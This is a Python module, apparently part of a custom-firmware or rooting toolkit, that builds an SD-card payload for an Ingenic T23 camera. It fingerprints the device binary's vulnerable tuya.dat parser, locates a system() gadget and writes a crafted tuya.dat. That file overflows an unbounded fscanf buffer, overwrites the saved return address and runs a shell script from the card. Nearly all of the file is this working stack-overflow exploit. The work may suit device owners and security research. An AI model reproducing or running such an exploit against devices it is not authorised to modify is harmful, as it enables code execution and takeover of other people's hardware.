"""Ingenic T23 (1K) SD payload and its first-time tuya.dat trigger."""
from pathlib import Path
import struct

from payload_common import install, install_common, install_script

BOOTSTRAP_COMMAND = b"sh /tmp/mnt/sdcard/factory/firstboot.sh"

# The vulnerable SD-card parser keeps its first unbounded fscanf destination at
# sp+0x120, saves ra at sp+0x164, and restores a 0x168-byte frame before
# returning. Therefore field+0x68 becomes caller-sp+0x20 at the gadget. The
# signatures below encode these offsets, so a build with a different frame
# layout does not match.
TUYA_PARSER_FRAME_SIZE = 0x168
TUYA_FIRST_FIELD_SP_OFFSET = 0x120
TUYA_SAVED_RA_SP_OFFSET = 0x164
SAVED_RA_OFFSET_FROM_FIELD = TUYA_SAVED_RA_SP_OFFSET - TUYA_FIRST_FIELD_SP_OFFSET
COMMAND_OFFSET_FROM_FIELD = TUYA_PARSER_FRAME_SIZE + 0x20 - TUYA_FIRST_FIELD_SP_OFFSET


def exact(*words: int) -> tuple[tuple[int, int], ...]:
    return tuple((word, 0xFFFFFFFF) for word in words)


TUYA_PARSER_PROLOGUE = exact(
    0x27BD0000 | (-TUYA_PARSER_FRAME_SIZE & 0xFFFF),  # addiu sp,sp,-0x168
    0x27A40060,  # addiu a0,sp,0x60
    0x24060040,  # li a2,0x40
    0x00002825,  # move a1,zero
    0xAFBF0000 | TUYA_SAVED_RA_SP_OFFSET,  # sw ra,0x164(sp)
    0xAFB20154,
    0xAFB0014C,
    0xAFB50160,
    0xAFB4015C,
    0xAFB30158,
    0xAFB10150,
)
TUYA_FIRST_FIELD_CLEAR = exact(
    0xAFA00000 | TUYA_FIRST_FIELD_SP_OFFSET,  # sw zero,0x120(sp)
    0xAFA00000 | (TUYA_FIRST_FIELD_SP_OFFSET + 4),
    0xAFA00000 | (TUYA_FIRST_FIELD_SP_OFFSET + 8),
    0xAFA00000 | (TUYA_FIRST_FIELD_SP_OFFSET + 12),
    0xA3A00000 | (TUYA_FIRST_FIELD_SP_OFFSET + 16),  # sb zero,0x130(sp)
)

# Control-flow context immediately around the parser's existing
# `system(sp + 0x20)` call. Values which are expected to move between builds
# are masked. The usable return address is word 7.
SYSTEM_SP20_CONTEXT = (
    (0x3C060000, 0xFFFF0000),  # lui a2,...
    (0x3C040000, 0xFFFF0000),  # lui a0,...
    (0x27A70020, 0xFFFFFFFF),  # addiu a3,sp,0x20
    (0x24C60000, 0xFFFF0000),  # addiu a2,a2,...
    (0x2405010C, 0xFFFFFFFF),  # li a1,0x10c
    (0x0C000000, 0xFC000000),  # jal ...
    (0x24840000, 0xFFFF0000),  # addiu a0,a0,...
    (0x0C000000, 0xFC000000),  # jal system
    (0x27A40020, 0xFFFFFFFF),  # addiu a0,sp,0x20
    (0x27A40420, 0xFFFFFFFF),  # addiu a0,sp,0x420
    (0x24060044, 0xFFFFFFFF),  # li a2,0x44
    (0x0C000000, 0xFC000000),  # jal ...
    (0x00002825, 0xFFFFFFFF),  # move a1,zero
)
SYSTEM_SP20_WORD_INDEX = 7


def elf32_load_segments(data: bytes) -> list[tuple[int, int, int]]:
    if len(data) < 52 or data[:4] != b"\x7fELF":
        raise ValueError("stone-main is not an ELF file")
    if data[4] != 1 or data[5] != 1:
        raise ValueError("stone-main must be a 32-bit little-endian ELF")

    e_machine = struct.unpack_from("<H", data, 18)[0]
    e_phoff = struct.unpack_from("<I", data, 28)[0]
    e_phentsize, e_phnum = struct.unpack_from("<HH", data, 42)
    if e_machine != 8:
        raise ValueError("stone-main is not a MIPS ELF")
    if e_phentsize < 32 or e_phoff > len(data):
        raise ValueError("stone-main has an invalid program-header table")
    if e_phnum > (len(data) - e_phoff) // e_phentsize:
        raise ValueError("stone-main has a truncated program-header table")

    segments: list[tuple[int, int, int]] = []
    for index in range(e_phnum):
        p_type, p_offset, p_vaddr, _p_paddr, p_filesz = struct.unpack_from(
            "<5I", data, e_phoff + index * e_phentsize
        )
        if p_type == 1:
            segments.append((p_offset, p_vaddr, p_filesz))
    return segments


def file_offset_to_vaddr(segments: list[tuple[int, int, int]], file_offset: int) -> int:
    for segment_offset, segment_vaddr, segment_size in segments:
        if segment_offset <= file_offset < segment_offset + segment_size:
            return segment_vaddr + file_offset - segment_offset
    raise ValueError(f"file offset 0x{file_offset:x} is not in an ELF load segment")


def find_word_contexts(data: bytes, context: tuple[tuple[int, int], ...]) -> list[int]:
    context_size = len(context) * 4
    matches: list[int] = []

    for offset in range(0, len(data) - context_size + 1, 4):
        for index, (value, mask) in enumerate(context):
            word = struct.unpack_from("<I", data, offset + index * 4)[0]
            if word & mask != value & mask:
                break
        else:
            matches.append(offset)
    return matches


def validate_tuya_overflow_layout(data: bytes, stone_main: Path) -> None:
    parser_matches = find_word_contexts(data, TUYA_PARSER_PROLOGUE)
    if len(parser_matches) != 1:
        raise ValueError(
            f"expected one vulnerable tuya.dat parser prologue in {stone_main}, "
            f"found {len(parser_matches)}"
        )
    parser_offset = parser_matches[0]
    nearby_fields = [
        offset for offset in find_word_contexts(data, TUYA_FIRST_FIELD_CLEAR)
        if parser_offset <= offset < parser_offset + 0x300
    ]
    if len(nearby_fields) != 1:
        raise ValueError(f"could not verify the tuya.dat first-field stack slot in {stone_main}")
    if b"%[^,],%[^,],%[^,],%[^,],\0" not in data:
        raise ValueError(f"unbounded tuya.dat fscanf format not found in {stone_main}")


def discover_system_sp20_gadget(stone_main: Path) -> int:
    data = stone_main.read_bytes()
    segments = elf32_load_segments(data)
    validate_tuya_overflow_layout(data, stone_main)
    matches = find_word_contexts(data, SYSTEM_SP20_CONTEXT)
    if len(matches) != 1:
        raise ValueError(
            f"expected one system(sp+0x20) gadget context in {stone_main}, found {len(matches)}"
        )
    gadget = file_offset_to_vaddr(segments, matches[0] + SYSTEM_SP20_WORD_INDEX * 4)
    if gadget > 0xFFFFFFFF:
        raise ValueError(f"gadget address 0x{gadget:x} does not fit in 32 bits")
    return gadget


def build_tuya_dat(command: bytes, saved_ra: int) -> bytes:
    if b"," in command:
        raise ValueError("command must not contain comma bytes")
    field = bytearray(b"A" * COMMAND_OFFSET_FROM_FIELD)
    struct.pack_into("<I", field, SAVED_RA_OFFSET_FROM_FIELD, saved_ra)
    field.extend(command + b"\0")
    return bytes(field) + b",B,C,D,\n"


def bootstrap_trigger(stone_main: Path) -> bytes:
    """Build tuya.dat for a stock 1K running exactly this stone/main."""
    return build_tuya_dat(BOOTSTRAP_COMMAND, discover_system_sp20_gadget(stone_main))


def write_payload(root: Path, trigger: bytes | None, *, low_power: bool, build_dir: Path) -> None:
    install_common(root, "1k", build_dir, {"STONE_LOW_POWER": int(low_power)})
    install_script(root, "factory/main", "t23_factory_main.sh")
    install_script(root, "factory/firstboot.sh", "t23_firstboot.sh")
    install_script(root, "custom/scripts/entrypoint_t23.sh", "t23_entrypoint.sh")
    (root / "logs").mkdir(exist_ok=True)
    if trigger is not None:
        install(root, "tuya.dat", trigger)
